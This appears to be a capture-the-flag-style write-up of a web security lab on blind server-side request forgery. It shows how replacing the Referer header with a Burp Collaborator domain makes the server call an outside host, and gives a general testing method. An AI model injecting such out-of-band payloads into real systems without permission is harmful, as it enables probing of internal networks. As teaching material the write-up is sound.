## 📌 Lab Overview

This lab contains analytics software that fetches the URL specified in the HTTP `Referer` header whenever a product page is loaded.

The objective is to abuse this functionality to make the application server send an HTTP request to the public **Burp Collaborator** server.

Because the response from the server is not directly returned to us, this is an example of **Blind SSRF** with **out-of-band (OOB) detection**.

---

# 🎯 Vulnerability

**Server-Side Request Forgery (SSRF)**

**Type:**

```text
Blind SSRF
+
Out-of-Band Detection
```

The interesting behavior is that the application processes the `Referer` header server-side.

Normally, the request looks like:

```http
GET /product?productId=1 HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Referer: https://YOUR-LAB-ID.web-security-academy.net/
```

The application uses the `Referer` value for analytics and makes a server-side request to that URL.

---

# 🔍 Identifying the SSRF

While inspecting:

```http
GET /product?productId=1 HTTP/2
```

I noticed the:

```http
Referer:
```

header:

```text
Referer: https://YOUR-LAB-ID.web-security-academy.net/
```

The important observation is that this value is not simply logged by the application.

The analytics software actually fetches the URL.

Therefore, the `Referer` header becomes an SSRF injection point.

---

# 🧪 Testing the Referer Header

I replaced the original `Referer` value with a Burp Collaborator payload:

```http
Referer: zmpgkqinj4wtsf4gorp4pv5kibo2cs0h.oastify.com/
```

The modified request becomes:

```http
GET /product?productId=1 HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Referer: https://zmpgkqinj4wtsf4gorp4pv5kibo2cs0h.oastify.com/
```

After sending the request, the lab was solved.

This confirms that the server-side analytics component fetched the attacker-controlled URL.

---

# 🌐 Why This Is Blind SSRF

In a normal SSRF vulnerability, we might be able to see the response from the internal server directly.

For example:

```text
Attacker
   ↓
Vulnerable Server
   ↓
Internal Server
   ↓
Response
   ↓
Attacker
```

With **Blind SSRF**, the response isn't returned to the attacker.

Instead:

```text
Attacker
   ↓
Vulnerable Server
   ↓
Internal Server
```

The attacker needs another mechanism to determine whether the request happened.

That's where **Out-of-Band (OOB) detection** becomes useful.

---

# 📡 Burp Collaborator / OOB Detection

A Burp Collaborator domain acts as a callback endpoint.

The attack flow is:

```text
Attacker
   │
   │ Referer: <Collaborator-domain>
   ▼
Vulnerable Application
   │
   │ Server-side request
   ▼
Burp Collaborator
   │
   │ Interaction received
   ▼
Attacker
```

If an interaction appears on Collaborator, we know that the target server made the request.

---

# 💥 Exploitation Flow

The complete exploitation chain was:

```text
GET /product?productId=1
        │
        ▼
Referer header
        │
        ▼
Attacker-controlled domain
        │
        ▼
Analytics software
        │
        ▼
Server-side HTTP request
        │
        ▼
Burp Collaborator
        │
        ▼
OOB interaction
```

This confirms the presence of a **blind SSRF** vulnerability.

---

# 🛠️ Burp Suite Workflow

### Step 1 — Open a product page

Visit a product page and intercept:

```http
GET /product?productId=1 HTTP/2
```

---

### Step 2 — Identify interesting headers

Inspect the request headers and notice:

```http
Referer:
```

For example:

```http
Referer: https://target.web-security-academy.net/
```

---

### Step 3 — Generate a Collaborator payload

Generate a unique Burp Collaborator/OAST payload.

Example:

```text
zmpgkqinj4wtsf4gorp4pv5kibo2cs0h.oastify.com
```

---

### Step 4 — Replace the Referer

Change:

```http
Referer: https://target.web-security-academy.net/
```

to:

```http
Referer: https://zmpgkqinj4wtsf4gorp4pv5kibo2cs0h.oastify.com/
```

---

### Step 5 — Send the request

Send:

```http
GET /product?productId=1 HTTP/2
```

---

### Step 6 — Check Collaborator

Poll Burp Collaborator for interactions.

If an interaction is received, it means:

```text
Target server
     ↓
Fetched attacker-controlled URL
     ↓
Collaborator received request
```

This proves the SSRF.

In this lab, the interaction confirmed the vulnerability and the lab was solved.

---

# 🔬 Why the `Referer` Header Is Interesting

The `Referer` header is normally considered client-controlled metadata.

Applications commonly use it for:

- Analytics
    
- Traffic tracking
    
- Logging
    
- Attribution
    
- Navigation statistics
    

But if backend software actually fetches the URL supplied in `Referer`, it becomes a potential SSRF sink.

Therefore, when testing SSRF, don't only look for obvious parameters such as:

```text
url=
uri=
link=
path=
dest=
redirect=
callback=
webhook=
```

Also inspect HTTP headers such as:

```text
Referer
Origin
Host
X-Forwarded-Host
X-Forwarded-For
```

when the application's behavior suggests they may be processed server-side.

---

# 🧠 Blind SSRF vs Normal SSRF

|Type|Server makes request|Response visible?|OOB useful?|
|---|--:|--:|--:|
|Normal SSRF|✅|Usually|Optional|
|Blind SSRF|✅|❌|✅|
|Blind SSRF + OOB|✅|❌|✅|

The key difference is whether the attacker can directly observe the response from the requested resource.

---

# 🔑 Important Lessons

## 1. SSRF doesn't have to be in a URL parameter

The injection point can be an HTTP header.

In this lab:

```text
Referer
```

was the SSRF sink.

---

## 2. Blind SSRF requires a detection mechanism

If you cannot see the response, use an OOB interaction to confirm that the request was made.

Common OOB techniques include:

```text
Burp Collaborator
OAST
DNS callbacks
HTTP callbacks
```

---

## 3. Use unique OOB payloads

Generate a unique payload for each test when possible.

This makes it easier to determine:

```text
Which request triggered the interaction?
```

---

## 4. Check for more than HTTP

An OOB interaction may reveal useful information such as:

```text
HTTP request
DNS lookup
Source IP
User-Agent
Requested hostname
```

The exact information depends on the OOB service and the target behavior.

---

# 🧪 General Blind SSRF Methodology

```text
1. Identify server-side URL fetching
        ↓
2. Find the input controlling the destination
        ↓
3. Inject a unique OOB domain
        ↓
4. Trigger the vulnerable functionality
        ↓
5. Monitor Collaborator/OAST
        ↓
6. Confirm the interaction
        ↓
7. Identify what protocol/request was made
        ↓
8. If authorized, test impact against appropriate targets
```

---

# 📝 Lab Summary

**Lab:**

```text
Blind SSRF with out-of-band detection
```

**Vulnerability:**

```text
Blind Server-Side Request Forgery
```

**Injection point:**

```text
Referer
```

**Original header:**

```http
Referer: https://YOUR-LAB-ID.web-security-academy.net/
```

**Modified header:**

```http
Referer: https://zmpgkqinj4wtsf4gorp4pv5kibo2cs0h.oastify.com/
```

**Detection method:**

```text
Burp Collaborator / OOB interaction
```

**Impact demonstrated:**

The analytics software made a server-side HTTP request to an attacker-controlled external domain, proving the existence of a blind SSRF vulnerability.

---

# 🧠 Mental Model

The most important thing to remember from this lab:

```text
Client-controlled input
        ↓
Server-side URL fetch
        ↓
No response visible
        ↓
OOB callback
        ↓
SSRF confirmed
```

> **When SSRF is blind, don't wait for the response — make the server call you back.**